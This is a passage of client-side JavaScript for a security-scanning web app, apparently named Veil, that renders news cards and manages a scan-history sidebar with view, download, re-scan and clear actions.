      renderNewsCards("essential-news-grid", data.essential_briefings || []);
      renderNewsCards("wiki-news-grid", data.wiki_news || []);
      renderNewsCards("live-news-grid", data.live_news || []);
    } catch {
      // Ignore transient errors
    } finally {
      btn.disabled = false;
    }
  }

  document.getElementById("refresh-news-btn").addEventListener("click", () => loadNews(true));

  // ---------------------------------------------------------------------------
  // WINDOW 9: Scan History (Lowest in Sidebar)
  // ---------------------------------------------------------------------------
  const HISTORY_STORAGE_KEY = "veil_recent_history_v1";
  const historyListEl = document.getElementById("history-list");
  const historyBadgeEl = document.getElementById("history-count-badge");

  function saveClientHistoryFallback(entry) {
    try {
      const current = JSON.parse(localStorage.getItem(HISTORY_STORAGE_KEY) || "[]");
      const filtered = current.filter((item) => item.id !== entry.id);
      filtered.unshift(entry);
      localStorage.setItem(HISTORY_STORAGE_KEY, JSON.stringify(filtered.slice(0, 10)));
    } catch {
      // Ignore storage errors
    }
  }

  function getClientHistoryFallback() {
    try {
      return JSON.parse(localStorage.getItem(HISTORY_STORAGE_KEY) || "[]");
    } catch {
      return [];
    }
  }

  async function refreshHistoryCount() {
    try {
      const res = await fetch("/api/history");
      if (res.ok) {
        const data = await res.json();
        const items = data.history.length ? data.history : getClientHistoryFallback();
        historyBadgeEl.textContent = String(items.length);
        return items;
      }
    } catch {
      // fallback below
    }
    const local = getClientHistoryFallback();
    historyBadgeEl.textContent = String(local.length);
    return local;
  }

  async function loadHistory() {
    const items = await refreshHistoryCount();
    historyListEl.innerHTML = "";
    if (!items.length) {
      const p = document.createElement("p");
      p.className = "muted";
      p.textContent = "No scans recorded yet. Analyze a URL, Email, or QR code to populate history.";
      historyListEl.appendChild(p);
      return;
    }

    items.forEach((entry) => {
      const row = document.createElement("div");
      row.className = "history-item";

      const left = document.createElement("div");
      left.className = "history-left";

      const tag = document.createElement("span");
      tag.className = `type-tag ${entry.scan_type}`;
      tag.textContent = entry.scan_type;

      const grade = document.createElement("span");
      grade.className = `grade-badge grade-${entry.grade}`;
      grade.textContent = `${entry.trust_score}/100 (${entry.grade})`;

      const info = document.createElement("div");
      const title = document.createElement("strong");
      title.textContent = entry.label;
      const meta = document.createElement("p");
      meta.className = "muted";
      meta.textContent = `${entry.risk_level} • ${entry.total_findings} finding(s) • ${entry.scanned_at}`;
      info.append(title, meta);

      left.append(tag, grade, info);

      const actions = document.createElement("div");
      actions.className = "history-actions";

      const viewBtn = document.createElement("button");
      viewBtn.type = "button";
      viewBtn.className = "btn-secondary";
      viewBtn.textContent = "View Report";
      viewBtn.addEventListener("click", () => {
        if (entry.scan_type === "url") {
          switchView("url-view");
          urlInput.value = entry.result.target.final_url;
          renderUrlDashboard(entry.result);
        } else if (entry.scan_type === "qr") {
          switchView("qr-view");
          renderQrDashboard(entry.result);
        } else if (entry.scan_type === "pdf") {
          switchView("pdf-view");
          renderPdfDashboard(entry.result);
        } else if (entry.scan_type === "text") {
          switchView("text-view");
          renderTextDashboard(entry.result);
        } else {
          switchView("email-view");
          renderEmailDashboard(entry.result);
        }
      });
      actions.appendChild(viewBtn);

      const dlBtn = document.createElement("button");
      dlBtn.type = "button";
      dlBtn.className = "btn-secondary";
      dlBtn.textContent = "Download";
      dlBtn.addEventListener("click", () => downloadSummaryReport(entry.scan_type, entry.result));
      actions.appendChild(dlBtn);

      if (entry.scan_type === "url") {
        const rescanBtn = document.createElement("button");
        rescanBtn.type = "button";
        rescanBtn.className = "btn-ghost";
        rescanBtn.textContent = "Re-Scan";
        rescanBtn.addEventListener("click", () => {
          switchView("url-view");
          runUrlAnalysis(entry.result.target.final_url);
        });
        actions.appendChild(rescanBtn);
      }

      row.append(left, actions);
      historyListEl.appendChild(row);
    });
  }

  document.getElementById("clear-history-btn").addEventListener("click", async () => {
    await fetch("/api/history", { method: "DELETE" }).catch(() => {});
    localStorage.removeItem(HISTORY_STORAGE_KEY);
    loadHistory();
  });

  // Modal close handlers
  document.getElementById("modal-close").addEventListener("click", () => {
    modal.hidden = true;
  });
  modal.addEventListener("click", (e) => {
    if (e.target === modal) modal.hidden = true;
  });

  // Initialize theme + history badge
  applyTheme(localStorage.getItem(THEME_STORAGE_KEY) || "dark");
  refreshHistoryCount();
})();
